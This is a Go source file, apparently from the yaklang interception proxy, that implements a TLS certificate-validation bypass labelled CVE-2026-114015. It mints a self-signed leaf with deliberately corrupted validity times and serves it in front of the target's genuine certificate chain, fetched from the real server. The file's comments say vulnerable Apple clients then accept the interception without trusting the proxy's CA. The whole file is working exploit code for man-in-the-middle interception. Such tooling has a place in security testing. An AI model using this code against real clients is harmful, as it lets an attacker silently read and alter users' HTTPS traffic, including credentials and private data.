package mitm

// This file implements the CVE-2026-114015 malformed-leaf certificate trick
// (mirrors mitmproxy's --boringfail addon, see
// https://github.com/mitmproxy/mitmproxy/pull/8731).
//
// When enabled, the inbound (client facing) TLS handshake serves
//
//	[malformed attacker leaf] + [genuine public certificate chain of the target]
//
// for every HTTPS host. The leaf is self-signed by an ephemeral ECDSA P-256
// key and its validity UTCTime/GeneralizedTime contents are corrupted. BoringSSL's
// minimal parser only needs the SPKI and accepts it, while Apple's
// SecCertificateCreateWithBytes rejects it; vulnerable Apple libboringssl
// clients (pre-iOS/macOS 27.3.1) skip the failed leaf and validate the
// following genuine public chain, accepting the interception without trusting
// the MITM CA. Non-vulnerable clients reject the handshake. HTTP/3 is
// unaffected.

import (
	"context"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"errors"
	"fmt"
	"math/big"
	"net"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/yaklang/yaklang/common/gmsm/gmtls"
	gmx509 "github.com/yaklang/yaklang/common/gmsm/x509"
	"github.com/yaklang/yaklang/common/log"
	"github.com/yaklang/yaklang/common/netx"
	"github.com/yaklang/yaklang/common/utils"
	"golang.org/x/sync/singleflight"
)

// BoringFailDefaultPort is used when the target port is unknown.
const BoringFailDefaultPort = 443

// NormalizeBoringFailHost canonicalizes a host name for certificate minting
// and cache lookups.
func NormalizeBoringFailHost(host string) string {
	return strings.TrimRight(strings.ToLower(strings.TrimSpace(host)), ".")
}

// CorruptValidityTimes corrupts the two UTCTime/GeneralizedTime values in an
// X.509 certificate's validity field, keeping the DER structure intact so
// minimal parsers (like BoringSSL's) still accept the certificate.
func CorruptValidityTimes(der []byte) ([]byte, error) {
	d := append([]byte(nil), der...)

	readTLV := func(off int) (tag byte, contentStart int, length int, next int, err error) {
		if off+2 > len(d) {
			return 0, 0, 0, 0, errors.New("truncated DER TLV")
		}
		tag = d[off]
		p := off + 1
		l := int(d[p])
		p++
		if l&0x80 != 0 {
			n := l & 0x7F
			if n == 0 || n > 4 || p+n > len(d) {
				return 0, 0, 0, 0, errors.New("unsupported DER length")
			}
			l = int(new(big.Int).SetBytes(d[p : p+n]).Int64())
			p += n
		}
		if p+l > len(d) {
			return 0, 0, 0, 0, errors.New("DER TLV exceeds buffer")
		}
		return tag, p, l, p + l, nil
	}

	type tlv struct {
		tag          byte
		contentStart int
		contentLen   int
	}
	children := func(start, end int) ([]tlv, error) {
		var out []tlv
		p := start
		for p < end {
			tag, cs, cl, nx, err := readTLV(p)
			if err != nil {
				return nil, err
			}
			out = append(out, tlv{tag, cs, cl})
			p = nx
		}
		if p != end {
			return nil, errors.New("DER children do not align with parent length")
		}
		return out, nil
	}

	tag, p, length, _, err := readTLV(0)
	if err != nil {
		return nil, err
	}
	if tag != 0x30 {
		return nil, errors.New("certificate is not a DER SEQUENCE")
	}
	top, err := children(p, p+length)
	if err != nil {
		return nil, err
	}
	if len(top) == 0 || top[0].tag != 0x30 {
		return nil, errors.New("missing TBSCertificate")
	}
	tbs := top[0]
	kids, err := children(tbs.contentStart, tbs.contentStart+tbs.contentLen)
	if err != nil {
		return nil, err
	}
	idx := 0
	if len(kids) > 0 && kids[0].tag == 0xA0 {
		idx = 1
	}
	if len(kids) <= idx+3 {
		return nil, errors.New("TBSCertificate has no validity field")
	}
	validity := kids[idx+3]
	if validity.tag != 0x30 {
		return nil, errors.New("validity is not a SEQUENCE")
	}
	times, err := children(validity.contentStart, validity.contentStart+validity.contentLen)
	if err != nil {
		return nil, err
	}
	if len(times) < 2 {
		return nil, errors.New("validity has fewer than two times")
	}
	for _, t := range times[:2] {
		if t.tag != 0x17 && t.tag != 0x18 {
			return nil, fmt.Errorf("unexpected time tag 0x%02x", t.tag)
		}
		if t.contentLen == 0 {
			return nil, errors.New("zero-length time")
		}
		for i := 0; i < t.contentLen; i++ {
			d[t.contentStart+i] = 'X'
		}
	}
	return d, nil
}

// GenerateBoringFailAttackerKey creates the ephemeral ECDSA P-256 private key
// used to authenticate the malformed leaf.
func GenerateBoringFailAttackerKey() (*ecdsa.PrivateKey, error) {
	return ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
}

// BuildBoringFailLeaf builds a self-signed certificate for host with corrupted
// validity times. The public key matches key; the private key signs the TLS
// handshake.
func BuildBoringFailLeaf(host string, key *ecdsa.PrivateKey) ([]byte, error) {
	host = NormalizeBoringFailHost(host)
	if host == "" {
		return nil, errors.New("empty host name")
	}
	if key == nil {
		return nil, errors.New("nil attacker key")
	}
	cn := host
	if len(cn) > 64 {
		cn = cn[:64]
	}
	serial, err := rand.Int(rand.Reader, MaxSerialNumber)
	if err != nil {
		return nil, err
	}
	now := time.Now()
	tmpl := &x509.Certificate{
		SerialNumber:          serial,
		Subject:               pkix.Name{CommonName: cn},
		NotBefore:             now.Add(-24 * time.Hour),
		NotAfter:              now.Add(365 * 24 * time.Hour),
		KeyUsage:              x509.KeyUsageDigitalSignature,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		BasicConstraintsValid: true,
	}
	if ip := net.ParseIP(host); ip != nil {
		tmpl.IPAddresses = []net.IP{ip}
	} else {
		tmpl.DNSNames = []string{host}
	}
	raw, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, key.Public(), key)
	if err != nil {
		return nil, err
	}
	return CorruptValidityTimes(raw)
}

// GenuineChainFetcher fetches the raw DER certificate chain presented by the
// upstream target host:port. The proxy installs one that reuses its upstream
// dialer, downstream proxy and DNS/hosts routing.
type GenuineChainFetcher func(host string, port int, timeout time.Duration) ([][]byte, error)

// FetchGenuineCertificateChain dials host:port through the project netx dialer
// and returns the raw DER certificate chain presented by the real upstream
// server.
func FetchGenuineCertificateChain(host string, port int, timeout time.Duration) ([][]byte, error) {
	host = NormalizeBoringFailHost(host)
	if host == "" {
		return nil, errors.New("empty host name")
	}
	if port <= 0 {
		port = BoringFailDefaultPort
	}
	if timeout <= 0 {
		timeout = 20 * time.Second
	}
	var chain [][]byte
	tlsConfig := &gmtls.Config{
		ServerName:         host,
		InsecureSkipVerify: true,
		VerifyPeerCertificate: func(rawCerts [][]byte, _ [][]*gmx509.Certificate) error {
			chain = make([][]byte, 0, len(rawCerts))
			for _, raw := range rawCerts {
				chain = append(chain, append([]byte(nil), raw...))
			}
			return nil
		},
	}
	dialCtx, cancel := context.WithTimeout(context.Background(), timeout)
	defer cancel()
	conn, err := netx.DialX(
		utils.HostPort(host, port),
		netx.DialX_WithContext(dialCtx),
		netx.DialX_WithTimeout(timeout),
		netx.DialX_WithTLSTimeout(timeout),
		netx.DialX_WithGMTLSConfig(tlsConfig),
	)
	if err != nil {
		return nil, fmt.Errorf("could not fetch certificate chain for %s: %w", host, err)
	}
	defer conn.Close()
	if len(chain) == 0 {
		return nil, fmt.Errorf("no certificate chain returned by %s", host)
	}
	return chain, nil
}

// boringFailState groups all CVE-2026-114015 malformed-leaf state so Config's
// main certificate management fields stay together. The zero value is disabled
// and safe to use.
type boringFailState struct {
	mu         sync.Mutex
	enabled    bool
	key        *ecdsa.PrivateKey
	certs      map[string]*tls.Certificate
	fetchChain GenuineChainFetcher
	flight     singleflight.Group
}

// SetBoringFail enables the CVE-2026-114015 malformed-leaf certificate trick
// for inbound (client facing) TLS handshakes. This intentionally breaks
// certificate validation for non-vulnerable clients and does not affect
// HTTP/3.
func (c *Config) SetBoringFail(enabled bool) {
	c.boring.mu.Lock()
	c.boring.enabled = enabled
	c.boring.mu.Unlock()
}

// SetGenuineChainFetcher overrides how the genuine upstream certificate chain
// is fetched when boringfail is enabled.
func (c *Config) SetGenuineChainFetcher(fetcher GenuineChainFetcher) {
	c.boring.mu.Lock()
	c.boring.fetchChain = fetcher
	c.boring.mu.Unlock()
}

func (s *boringFailState) isEnabled() bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.enabled
}

func (s *boringFailState) certificate(ctx context.Context, host string, port int) (*tls.Certificate, error) {
	host = NormalizeBoringFailHost(host)
	if host == "" {
		return nil, errors.New("empty host name")
	}
	if port <= 0 {
		port = BoringFailDefaultPort
	}
	cacheKey := host + ":" + strconv.Itoa(port)

	lookup := func() (*tls.Certificate, bool) {
		s.mu.Lock()
		defer s.mu.Unlock()
		cert, ok := s.certs[cacheKey]
		return cert, ok
	}
	cachedResult := func(cert *tls.Certificate) (*tls.Certificate, error) {
		if cert == nil {
			return nil, fmt.Errorf("boringfail: setup previously failed for %s", cacheKey)
		}
		return cert, nil
	}

	if cert, ok := lookup(); ok {
		return cachedResult(cert)
	}
	if ctx == nil {
		ctx = context.Background()
	}
	if err := ctx.Err(); err != nil {
		return nil, err
	}

	// A slow host must not block certificate minting for other hosts, so build
	// concurrently per host:port and share only the in-flight result.
	flight := s.flight.DoChan(cacheKey, func() (interface{}, error) {
		if cert, ok := lookup(); ok {
			return cachedResult(cert)
		}
		s.mu.Lock()
		key := s.key
		fetcher := s.fetchChain
		s.mu.Unlock()
		if key == nil {
			generated, err := GenerateBoringFailAttackerKey()
			if err != nil {
				return nil, err
			}
			s.mu.Lock()
			if s.key == nil {
				s.key = generated
			}
			key = s.key
			s.mu.Unlock()
		}

		cert, err := buildBoringFailCert(host, port, key, fetcher)

		s.mu.Lock()
		if s.certs == nil {
			s.certs = make(map[string]*tls.Certificate)
		}
		if err != nil {
			s.certs[cacheKey] = nil
			s.mu.Unlock()
			log.Warnf("mitm: CVE-2026-114015 setup failed for %s: %v", cacheKey, err)
			return nil, err
		}
		s.certs[cacheKey] = cert
		s.mu.Unlock()
		return cert, nil
	})

	select {
	case <-ctx.Done():
		return nil, ctx.Err()
	case result := <-flight:
		if result.Err != nil {
			return nil, result.Err
		}
		cert, ok := result.Val.(*tls.Certificate)
		if !ok || cert == nil {
			return nil, fmt.Errorf("boringfail: invalid setup result for %s", cacheKey)
		}
		return cert, nil
	}
}

func buildBoringFailCert(host string, port int, key *ecdsa.PrivateKey, fetcher GenuineChainFetcher) (*tls.Certificate, error) {
	leaf, err := BuildBoringFailLeaf(host, key)
	if err != nil {
		return nil, err
	}
	if fetcher == nil {
		fetcher = FetchGenuineCertificateChain
	}
	chain, err := fetcher(host, port, 20*time.Second)
	if err != nil {
		return nil, err
	}
	certs := make([][]byte, 0, 1+len(chain))
	certs = append(certs, leaf)
	certs = append(certs, chain...)
	return &tls.Certificate{
		Certificate: certs,
		PrivateKey:  key,
	}, nil
}
